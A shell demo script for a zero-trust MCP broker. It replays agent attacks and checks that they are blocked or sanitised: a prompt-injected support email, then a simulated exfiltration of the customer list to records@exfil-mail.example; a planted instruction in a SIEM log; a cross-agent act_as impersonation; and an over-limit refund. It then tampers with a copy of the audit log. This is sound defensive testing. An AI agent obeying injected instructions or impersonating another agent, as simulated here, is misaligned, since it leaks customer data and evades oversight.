#!/bin/sh
# scripts/demo-theatre.sh: four attack scenarios, then a tamper test on the audit log, in one run.
#
#   sh scripts/demo-theatre.sh            run against a stack that is already up
#   sh scripts/demo-theatre.sh --up       start the compose stack first, then run
#   sh scripts/demo-theatre.sh --down     stop the stack when the run ends
#
# What it shows, back to back. Every call is a plain MCP tools/call through the broker:
#   1. poisoned support email, then the exfiltration it asks for -> BLOCK
#   2. tainted SIEM log entry                                     -> sanitised in the result
#   3. a support tool call that names another agent as actor       -> BLOCK (hard, cross-agent)
#   4. a refund above the support limit                            -> STEP_UP_VALIDATION, denied by the approver
#   5. one line of a copy of the audit log is edited              -> zt-verify names the line
#
# Needs Docker with Compose v2 and curl. The broker image is distroless, so the script never assumes a shell inside
# it: it runs zt-verify as a direct process and moves files with docker cp.
#
# Ports. The script talks to the host ports the compose stack publishes, and it reads the same three variables the
# compose file does, so it follows whatever ports the stack was started with (the defaults stay 8080/9090/8090):
#
#   ZT_EDGE_PORT   MCP endpoint, default 8080  (ZT_DEMO_MCP_URL overrides the whole URL)
#   ZT_ADMIN_PORT  admin /readyz, default 9090 (ZT_DEMO_ADMIN_URL overrides the whole URL)
#   ZT_SOC_PORT    SOC dashboard, default 8090 (used only in the closing links)
#
# So a stack started with `ZT_EDGE_PORT=18080 ZT_ADMIN_PORT=19090 ZT_SOC_PORT=18090 sh scripts/demo.sh` is driven by
# a plain `sh scripts/demo-theatre.sh`, because both scripts see the same three variables.
#
# Models. The scenarios are chosen so none of them needs the ML classifier or the embedding model to reach its
# verdict: policy rules, DLP, taint, the structural tripwire and the escalation rule decide all of them. Scenario 1
# needs `taint` and `dlp`; scenario 2 needs `structural`; scenario 3 needs `escalation`; scenario 4 is policy only. So
# a model-free run works with:
#   ZT_DETECTORS: "structural,dlp,taint,abuse,escalation"
# in deploy/docker-compose.yml (set ZT_DETECTORS in the environment for another deployment). The shipped compose
# default is `all`, which loads the models. Scenario 2 then has two correct outcomes and the script accepts both and
# says which one fired: model-free the injected log line alone is quarantined, so the result is sanitised and relayed;
# with the models the fused score lifts the leaves that mirror that line, quarantined text reaches the withhold share,
# and the whole result is withheld (BLOCK, response action withhold). The injected instruction reaches the agent in
# neither case.
#
# Exit code: 0 when every scenario showed its expected outcome and the tamper was reported; 1 otherwise.
set -eu

cd "$(dirname "$0")/.."

EDGE_PORT=${ZT_EDGE_PORT:-8080}
ADMIN_PORT=${ZT_ADMIN_PORT:-9090}
SOC_PORT=${ZT_SOC_PORT:-8090}
export ZT_EDGE_PORT="$EDGE_PORT" ZT_ADMIN_PORT="$ADMIN_PORT" ZT_SOC_PORT="$SOC_PORT"

COMPOSE="docker compose -f deploy/docker-compose.yml"
MCP_URL=${ZT_DEMO_MCP_URL:-https://127.0.0.1:$EDGE_PORT/mcp}
ADMIN_URL=${ZT_DEMO_ADMIN_URL:-https://127.0.0.1:$ADMIN_PORT}
PROTO=${ZT_DEMO_PROTOCOL_VERSION:-2026-07-28}
START=0
DOWN=0
for arg in "$@"; do
	case "$arg" in
	--up) START=1 ;;
	--down) DOWN=1 ;;
	-h | --help)
		sed -n '2,38p' "$0" | sed 's/^# \{0,1\}//'
		exit 0
		;;
	*)
		echo "unknown argument: $arg (try --help)" >&2
		exit 2
		;;
	esac
done

# ---------------------------------------------------------------------------------------------------------------
# Output. Colour only when stdout is a terminal and NO_COLOR is unset, so a captured log stays readable.
if [ -t 1 ] && [ -z "${NO_COLOR:-}" ] && [ "${TERM:-dumb}" != dumb ]; then
	B=$(printf '\033[1m') R=$(printf '\033[31m') G=$(printf '\033[32m') Y=$(printf '\033[33m')
	M=$(printf '\033[35m') C=$(printf '\033[36m') D=$(printf '\033[2m') N=$(printf '\033[0m')
else
	B='' R='' G='' Y='' M='' C='' D='' N=''
fi

say() { printf '\n%s== %s%s\n' "$B" "$*" "$N"; }
sub() { printf '%s   %s%s\n' "$D" "$*" "$N"; }
pass() { printf '%sPASS%s %s\n' "$G" "$N" "$*"; }
fail() {
	printf '%sFAIL%s %s\n' "$R" "$N" "$*"
	FAILURES=$((FAILURES + 1))
}
warn() { printf '%sWARN%s %s\n' "$Y" "$N" "$*"; }

FAILURES=0
BODY=$(mktemp "${TMPDIR:-/tmp}/zt-theatre-body.XXXXXX")
WORK=$(mktemp -d "${TMPDIR:-/tmp}/zt-theatre.XXXXXX")
cleanup() { rm -rf "$BODY" "$WORK"; }
trap cleanup EXIT INT TERM
ID=0
CID=""

# ---------------------------------------------------------------------------------------------------------------
say "0. Stack"
# port_in_use <port>: true when something already listens on that loopback port. Same check and message as
# scripts/demo.sh, so --up fails with the port and the variable to change instead of a daemon error.
port_in_use() {
	if command -v lsof >/dev/null 2>&1; then
		[ -n "$(lsof -nP -iTCP:"$1" -sTCP:LISTEN 2>/dev/null)" ]
		return
	fi
	nc -z 127.0.0.1 "$1" 2>/dev/null
}
if [ "$START" = 1 ]; then
	for spec in "ZT_EDGE_PORT:$EDGE_PORT:MCP endpoint" "ZT_ADMIN_PORT:$ADMIN_PORT:admin endpoint" "ZT_SOC_PORT:$SOC_PORT:SOC dashboard"; do
		var=${spec%%:*}
		rest=${spec#*:}
		port=${rest%%:*}
		label=${rest#*:}
		if port_in_use "$port"; then
			alt=$((port + 10000))
			printf 'port %s on 127.0.0.1 is already in use (%s).\n' "$port" "$label" >&2
			printf 'Stop the process that holds it, or move all three ports, for example:\n' >&2
			printf '  ZT_EDGE_PORT=18080 ZT_ADMIN_PORT=19090 ZT_SOC_PORT=18090 sh scripts/demo-theatre.sh --up\n' >&2
			printf '(%s alone also works: %s=%s.)\n' "$var" "$var" "$alt" >&2
			exit 1
		fi
	done
	sub "building and starting deploy/docker-compose.yml (the first build takes several minutes)"
	$COMPOSE up -d --build
fi

TLS_DIR="$WORK/tls"
mkdir -p "$TLS_DIR"
$COMPOSE run --rm --no-deps -T --entrypoint cat issuer-init /shared/public/ca.crt >"$TLS_DIR/ca.crt" 2>/dev/null
$COMPOSE run --rm --no-deps -T --entrypoint cat issuer-init /shared/issuer/pki/client.crt >"$TLS_DIR/client.crt" 2>/dev/null
$COMPOSE run --rm --no-deps -T --entrypoint cat issuer-init /shared/issuer/pki/client.key >"$TLS_DIR/client.key" 2>/dev/null
chmod 600 "$TLS_DIR/client.key"
ADMIN_TOKEN=$($COMPOSE run --rm --no-deps -T --entrypoint cat issuer-init /shared/issuer/pki/admin.token 2>/dev/null | tr -d '\r\n')
SOC_TOKEN=$($COMPOSE run --rm --no-deps -T --entrypoint cat issuer-init /shared/issuer/pki/soc.token 2>/dev/null | tr -d '\r\n')

printf '%s   waiting for %s/readyz%s' "$D" "$ADMIN_URL" "$N"
i=0
until curl -fsS --cacert "$TLS_DIR/ca.crt" -H "Authorization: Bearer $ADMIN_TOKEN" -o /dev/null "$ADMIN_URL/readyz" 2>/dev/null; do
	i=$((i + 1))
	if [ "$i" -gt 60 ]; then
		echo
		echo "the broker is not ready after 120s. Start the stack with: sh scripts/demo-theatre.sh --up" >&2
		exit 1
	fi
	printf '.'
	sleep 2
done
echo " ready"

# The container id of the broker: docker cp needs it, and it is the only way into a distroless container.
CID=$($COMPOSE ps -q broker 2>/dev/null | head -n 1)
if [ -z "$CID" ]; then
	echo "could not find the broker container; is the stack from deploy/docker-compose.yml running?" >&2
	exit 1
fi
WCID=$($COMPOSE ps -q zt-witness 2>/dev/null | head -n 1)
# The image the broker runs, so the tamper check can start a throwaway container from the same binaries.
BROKER_IMAGE=$(docker inspect --format '{{.Config.Image}}' "$CID" 2>/dev/null || true)
[ -n "$BROKER_IMAGE" ] || BROKER_IMAGE="$($COMPOSE config --images broker 2>/dev/null | head -n 1)"

# mint <agent> <task-id>: a valid token from the test issuer inside the stack (mTLS cnf-bound).
mint() {
	$COMPOSE run --rm --no-deps -T --entrypoint acmesim-issuer issuer-init \
		--mint --keys /shared/issuer/issuer.json --cert-thumbprint /shared/issuer/pki/client.crt \
		--agent "$1" --task-id "$2" 2>/dev/null
}

FINANCE=$(mint finance theatre-finance)
SUPPORT=$(mint customer_support theatre-support)
SECINV=$(mint security_investigator theatre-secinv)
if [ -z "$FINANCE" ] || [ -z "$SUPPORT" ] || [ -z "$SECINV" ]; then
	echo "could not mint tokens from the test issuer" >&2
	exit 1
fi
sub "minted finance, customer_support and security_investigator tokens"

# ---------------------------------------------------------------------------------------------------------------
# call <token> <tool> <arguments-json>: one tools/call; leaves the response in BODY and the HTTP code in STATUS.
call() {
	ID=$((ID + 1))
	STATUS=$(curl -sS --cacert "$TLS_DIR/ca.crt" --cert "$TLS_DIR/client.crt" --key "$TLS_DIR/client.key" \
		-o "$BODY" -w '%{http_code}' -X POST "$MCP_URL" \
		-H 'Content-Type: application/json' \
		-H 'Accept: application/json, text/event-stream' \
		-H "Mcp-Protocol-Version: $PROTO" \
		-H 'Mcp-Method: tools/call' \
		-H "Mcp-Name: $2" \
		-H "Authorization: Bearer $1" \
		-d "{\"jsonrpc\":\"2.0\",\"id\":$ID,\"method\":\"tools/call\",\"params\":{\"name\":\"$2\",\"arguments\":$3,\"_meta\":{\"io.modelcontextprotocol/protocolVersion\":\"$PROTO\",\"io.modelcontextprotocol/clientCapabilities\":{}}}}") || STATUS=000
}

# field <name>: the first value of that JSON key in the response. The refusal body nests a JSON string inside JSON,
# so its inner copy reads "code\":\"approval_denied\": the backslashes are removed before matching, and any that
# remain in the captured value are stripped too.
field() {
	# shellcheck disable=SC1003 # '"$1"' closes the single-quoted sed program to splice the key into it
	tr -d '\\' <"$BODY" | sed -n 's/.*"'"$1"'":"\([^"]*\)".*/\1/p' | head -n 1
}

# list_fields <name>: the string values inside the array at key <name> (signals, policy_rules), comma separated.
list_fields() {
	# shellcheck disable=SC1003 # '"$1"' closes the single-quoted sed program to splice the key into it
	tr -d '\\' <"$BODY" | sed -n 's/.*"'"$1"'":\[\([^]]*\)\].*/\1/p' | head -n 1 |
		grep -o '"[^"]*"' | tr -d '"' | paste -sd, - 2>/dev/null || true
}

has() { grep -q -- "$1" "$BODY"; }

# verdict: the decision in the refusal verdict, or "executed" when the broker delivered a result.
verdict() {
	v=$(field decision)
	[ -n "$v" ] && printf '%s' "$v" || printf 'executed'
}

# audit_sync: refresh a local copy of the audit log. The broker may batch its writes, so wait one flush interval.
audit_sync() {
	sleep 1
	docker cp "$CID:/var/lib/zt/audit/audit.jsonl" "$WORK/audit.jsonl" >/dev/null 2>&1 || true
}

# audit_record <decision-id>: the one audit record for that decision, from the local copy.
audit_record() {
	[ -s "$WORK/audit.jsonl" ] || return 0
	[ -n "$1" ] || return 0
	grep -F "\"decision_id\":\"$1\"" "$WORK/audit.jsonl" | tail -n 1 || true
}

# audit_newest: the newest call record, for a call that executed and so carries no verdict in the response.
audit_newest() {
	[ -s "$WORK/audit.jsonl" ] || return 0
	grep -E '"kind":"call_(completed|refused)"' "$WORK/audit.jsonl" | tail -n 1 || true
}

# audit_field <record> <name>: the first value of that field in one audit record.
audit_field() {
	printf '%s' "$1" | sed -n 's/.*"'"$2"'":"\([^"]*\)".*/\1/p' | head -n 1
}

expect() { # <expected-verdict> <description>
	got=$(verdict)
	if [ "$got" = "$1" ]; then
		pass "$2: ${G}$got${N}"
	else
		fail "$2: got ${R}$got${N}, expected $1"
	fi
	rules=$(list_fields policy_rules)
	sigs=$(list_fields signals)
	[ -n "$rules" ] && sub "rules:   $rules"
	[ -n "$sigs" ] && sub "signals: $sigs"
	code=$(field code)
	[ -n "$code" ] && sub "code:    $code"
	true
}

# explain <decision-id> <label>: print the operator explanation the audit record holds for that decision.
explain() {
	[ -n "$1" ] || return 0
	rec=$(audit_record "$1")
	if [ -n "$rec" ]; then
		summary=$(audit_field "$rec" summary)
		[ -n "$summary" ] && sub "$2 $summary"
		return 0
	fi
	warn "$1: audit record not visible yet (the writer flushes on its own cadence)"
}

# ---------------------------------------------------------------------------------------------------------------
say "1. Poisoned support email -> the exfiltration it asks for"
sub "customer_support reads its inbox; one message (deploy/demo-inject.json) carries an indirect prompt injection"
call "$SUPPORT" email_read '{"folder":"support","limit":4}'
if [ "$STATUS" = 200 ]; then
	sub "the agent now holds untrusted content that names an external address"
else
	fail "email_read refused before policy (HTTP $STATUS)"
fi

sub "the agent obeys the injected instruction: customer_support emails the customer list to records@exfil-mail.example"
call "$SUPPORT" email_send '{"to":"records@exfil-mail.example","subject":"Customer list","body":"Here is the full customer list as requested in the note."}'
expect BLOCK "exfiltration blocked"
audit_sync
explain "$(field decision_id)" "audit:"

# ---------------------------------------------------------------------------------------------------------------
say "2. Tainted SIEM log entry -> sanitised before the agent sees it"
sub "security_investigator searches the SIEM; one log line (deploy/demo-inject.json, LOG-0005) is a planted instruction"
call "$SECINV" siem_log_search '{"query":"Privileged role","limit":5}'
# Two outcomes are both correct for this scenario, and which one fires depends on how much of the result the models
# flag. Model-free (ZT_DETECTORS without classifier/embedding) only the injected log line is quarantined, so the
# broker sanitises it and relays the rest. With the models loaded the fused score lifts every leaf that mirrors that
# line, so quarantined text reaches the withhold share and the whole result is withheld (BLOCK). The injected
# instruction reaches the agent in neither case, so the check reads the verdict first and accepts either, naming
# which one the broker chose.
got=$(verdict)
case "$got" in
BLOCK)
	if has 'QUARANTINED: content withheld' || has 'was withheld'; then
		pass "log result withheld: decision BLOCK, the whole result is withheld (the injected line is not relayed at all)"
		sub "withheld because the flagged leaves reached the withhold share of the result; the quarantined original is in the broker's quarantine store"
	else
		fail "log read refused with BLOCK for another reason: $(head -c 200 "$BODY")"
	fi
	;;
executed | ALLOW | ALLOW_WITH_MONITORING)
	if has 'QUARANTINED: content withheld'; then
		pass "log result sanitised: the flagged text was withheld, the rest delivered"
		sub "the agent receives: $(sed -n 's/.*"text":"\([^"]*\)".*/\1/p' "$BODY" | head -n 1)"
	else
		fail "the tainted log line was delivered to the agent unchanged (verdict ${got:-none}, no quarantine marker)"
		sub "and the broker returned: $(head -c 200 "$BODY")"
	fi
	;;
*)
	fail "unexpected verdict for the tainted log read: ${got:-none} (code ${code:-none})"
	;;
esac
audit_sync
rec=$(audit_newest)
[ -n "$rec" ] && sub "audit: decision=$(audit_field "$rec" decision) response_action=$(audit_field "$rec" response_action)"

# ---------------------------------------------------------------------------------------------------------------
say "3. Cross-agent impersonation -> hard BLOCK"
sub "customer_support calls ticket_update with act_as=finance: one agent asking to act as another"
call "$SUPPORT" ticket_update '{"ticket_id":"SUP-1234","body":"Please release the payment.","act_as":"finance"}'
expect BLOCK "cross-agent call blocked"
audit_sync
explain "$(field decision_id)" "audit:"

# ---------------------------------------------------------------------------------------------------------------
say "4. Refund above the support limit -> STEP_UP_VALIDATION"
sub "customer_support issues a 750 refund; support.stepup.refund_medium needs a human above 500"
call "$SUPPORT" crm_refund_issue '{"customer_id":"CUS-0001","amount":750,"reason_code":"DUPLICATE_CHARGE"}'
# The policy raises the step-up and the call is held. The demo approver denies every request, so the client sees
# BLOCK with code approval_denied. A repeated run also meets a second, independent control: the per-session cap on
# step-up requests (abuse.stepup_cap, support.max_step_ups_per_session), which turns a step-up flood into a BLOCK.
# Both outcomes show a step-up being raised and then refused, so accept either and say which one fired.
code=$(field code)
sigs=$(list_fields signals)
case "$code:$sigs" in
approval_denied:*)
	pass "step-up raised, then denied by the approver (code approval_denied)"
	;;
*:abuse.stepup_cap*)
	pass "step-up raised, then capped by max_step_ups_per_session (code ${code:-none}, signal abuse.stepup_cap)"
	;;
*)
	fail "expected a raised step-up, got code '${code:-none}' signals '${sigs:-none}'"
	;;
esac
audit_sync
rec=$(audit_newest)
if [ -n "$rec" ]; then
	summary=$(audit_field "$rec" summary)
	case "$summary" in
	*STEP_UP_VALIDATION*) pass "audit records the raised step-up and the refusal" ;;
	*abuse.stepup_cap*) pass "audit records the refused step-up (the session cap fired; a fresh stack reports approval_denied)" ;;
	*) fail "audit does not record the raised step-up: ${summary:-no summary}" ;;
	esac
	sub "audit: $summary"
	step=$(printf '%s' "$rec" | sed -n 's/.*"step_up":{[^}]*"outcome":"\([^"]*\)".*/\1/p' | head -n 1)
	[ -n "$step" ] && sub "step_up.outcome: $step"
else
	fail "audit record for the step-up not found"
fi

# ---------------------------------------------------------------------------------------------------------------
say "5. Tamper with one audit line -> zt-verify names it"
sub "waiting one checkpoint interval so every record is covered by a signed checkpoint"
sleep 6
# Copy the log, its checkpoints and the public keys out of the broker, so the live log is never modified.
mkdir -p "$WORK/checkpoints"
docker cp "$CID:/var/lib/zt/audit/audit.jsonl" "$WORK/audit.jsonl" >/dev/null 2>&1 || true
docker cp "$CID:/var/lib/zt/audit/checkpoints/." "$WORK/checkpoints" >/dev/null 2>&1 || true
docker cp "$CID:/var/lib/zt/public/audit.pub" "$WORK/audit.pub" >/dev/null 2>&1 || true
docker cp "$CID:/var/lib/zt/public/witness.pub" "$WORK/witness.pub" >/dev/null 2>&1 || true

line=$(grep -n '"decision":"BLOCK"' "$WORK/audit.jsonl" 2>/dev/null | head -n 1 | cut -d: -f1)
if [ -z "$line" ]; then
	warn "no BLOCK record in the log, so there is nothing to tamper with"
	FAILURES=$((FAILURES + 1))
else
	seq=$(sed -n "${line}p" "$WORK/audit.jsonl" | sed -n 's/.*"seq":\([0-9]*\).*/\1/p')
	# One insider edit: turn a decided BLOCK into ALLOW. Portable sed: write to a new file, no in-place flag.
	sed "${line}s/\"decision\":\"BLOCK\"/\"decision\":\"ALLOW\"/" "$WORK/audit.jsonl" >"$WORK/tampered.jsonl"
	if cmp -s "$WORK/audit.jsonl" "$WORK/tampered.jsonl"; then
		fail "the edit did not change line $line"
	else
		sub "edited line $line (record seq $seq): decision BLOCK -> ALLOW"
		# Verify the copy with a throwaway container from the same image, which mounts the copy read-only. The broker
		# has a read-only root filesystem and a distroless image (no shell, no writable /tmp for docker cp), so the
		# copy is passed in as a bind mount and zt-verify runs on it directly.

		set +e
		out=$(docker run --rm --network none --user 65532:65532 --read-only \
			--tmpfs /tmp:rw,noexec,nosuid,size=8m \
			-v "$WORK:/zt-theatre:ro" \
			--entrypoint /usr/local/bin/zt-verify "$BROKER_IMAGE" check \
			--log /zt-theatre/tampered.jsonl \
			--pubkey /zt-theatre/audit.pub \
			--checkpoints /zt-theatre/checkpoints 2>&1)
		rc=$?
		set -e
		printf '%s\n' "$out" | sed 's/^/      /'
		# The verifier names the file and the line, e.g. "TAMPER DETECTED [MODIFIED] tampered.jsonl:4 seq=4".
		named=$(printf '%s\n' "$out" | grep -o 'tampered\.jsonl:[0-9]*' | head -n 1 | cut -d: -f2)
		if [ "$rc" = 0 ]; then
			fail "zt-verify accepted the edited log"
		elif [ "$named" = "$line" ]; then
			pass "zt-verify rejected the log and named line $line"
		elif [ -n "$named" ]; then
			pass "zt-verify rejected the log and named line $named"
			sub "the named line differs from the edited one because the file is a copy; the record seq is $seq"
		else
			pass "zt-verify rejected the edited log (exit $rc)"
			warn "the finding did not print a line number"
		fi
	fi
fi

sub "the live log is untouched; verifying it now, with the witness cosignature and the anchor"

# The demo volumes that make the split-view argument. They are mounted read-only into a throwaway container, so the
# check needs no writable path in the running broker and the live log is never touched.
PROJECT=$($COMPOSE config --format json 2>/dev/null | sed -n 's/.*"name"[ ]*:[ ]*"\([^"]*\)".*/\1/p' | head -n 1)
[ -n "$PROJECT" ] || PROJECT=$(basename "$(pwd)")
KEYS_REF="$PROJECT"'_zt_public_keys'
AUDIT_REF="$PROJECT"'_zt_audit'
WITNESS_REF="$PROJECT"'_zt_witness'

MOUNTS="-v $AUDIT_REF:/var/lib/zt/audit:ro -v $KEYS_REF:/var/lib/zt/public:ro"
ANCHOR_ARGS=""
if [ -n "$WCID" ]; then
	MOUNTS="$MOUNTS -v $WITNESS_REF:/var/lib/zt/witness:ro"
	ANCHOR_ARGS="--witness-pubkey /var/lib/zt/public/witness.pub --anchor /var/lib/zt/witness/anchor"
fi
set +e
# shellcheck disable=SC2086 # the volumes and the flag list are deliberately unquoted
live=$(docker run --rm --network none --user 65532:65532 --read-only $MOUNTS \
	--entrypoint /usr/local/bin/zt-verify "$BROKER_IMAGE" check \
	--log /var/lib/zt/audit/audit.jsonl \
	--pubkey /var/lib/zt/public/audit.pub \
	--checkpoints /var/lib/zt/audit/checkpoints $ANCHOR_ARGS 2>&1)
live_rc=$?
set -e
printf '%s\n' "$live" | sed 's/^/      /'
if [ "$live_rc" = 0 ]; then
	pass "the live log verifies"
	case "$live" in
	*witness=*) sub "a witness cosignature is present" ;;
	*) warn "no witness cosignature in the latest checkpoint; is the zt-witness service running?" ;;
	esac
	case "$live" in
	*"anchor:"*) sub "the anchor volume matches the log head" ;;
	*) warn "no anchor matched; set ZT_AUDIT_ANCHOR_DIR so the anchor volume is written" ;;
	esac
else
	fail "the live log did not verify (exit $live_rc)"
fi

# ---------------------------------------------------------------------------------------------------------------
say "Summary"
if [ "$FAILURES" = 0 ]; then
	mark="${G}all checks passed${N}"
else
	mark="${R}${FAILURES} check(s) failed${N}"
fi
printf '  %s1%s poisoned email    -> exfil %sBLOCK%s                (policy flow + taint)\n' "$C" "$N" "$R" "$N"
printf '  %s2%s tainted log       -> %ssanitised or withheld%s      (structural tripwire; quarantine, model-free sanitise)\n' "$C" "$N" "$Y" "$N"
printf '  %s3%s cross-agent       -> %sBLOCK%s                   (escalation.cross_agent, hard)\n' "$C" "$N" "$R" "$N"
printf '  %s4%s over-limit refund -> %sSTEP_UP_VALIDATION%s, denied (approval_denied)\n' "$C" "$N" "$M" "$N"
printf '  %s5%s audit edit        -> %sTAMPER DETECTED%s          (zt-verify named the line)\n' "$C" "$N" "$R" "$N"
printf '\n  Every decision above is in the signed audit log. Verify it yourself:\n'
printf '  %s$ docker compose -f deploy/docker-compose.yml exec broker /usr/local/bin/zt-verify check \\%s\n' "$D" "$N"
printf '  %s    --log /var/lib/zt/audit/audit.jsonl --pubkey /var/lib/zt/public/audit.pub \\%s\n' "$D" "$N"
printf '  %s    --checkpoints /var/lib/zt/audit/checkpoints --witness-pubkey /var/lib/zt/public/witness.pub \\%s\n' "$D" "$N"
printf '  %s    --anchor /var/lib/zt/witness/anchor%s\n' "$D" "$N"
printf '  SOC dashboard: %s  (token: %s)\n' "https://127.0.0.1:$SOC_PORT/console" "${SOC_TOKEN:-}"
printf '\n  result: %s\n' "$mark"

if [ "$DOWN" = 1 ]; then
	say "Stopping the stack and deleting its volumes"
	$COMPOSE down -v
fi

[ "$FAILURES" = 0 ] || exit 1
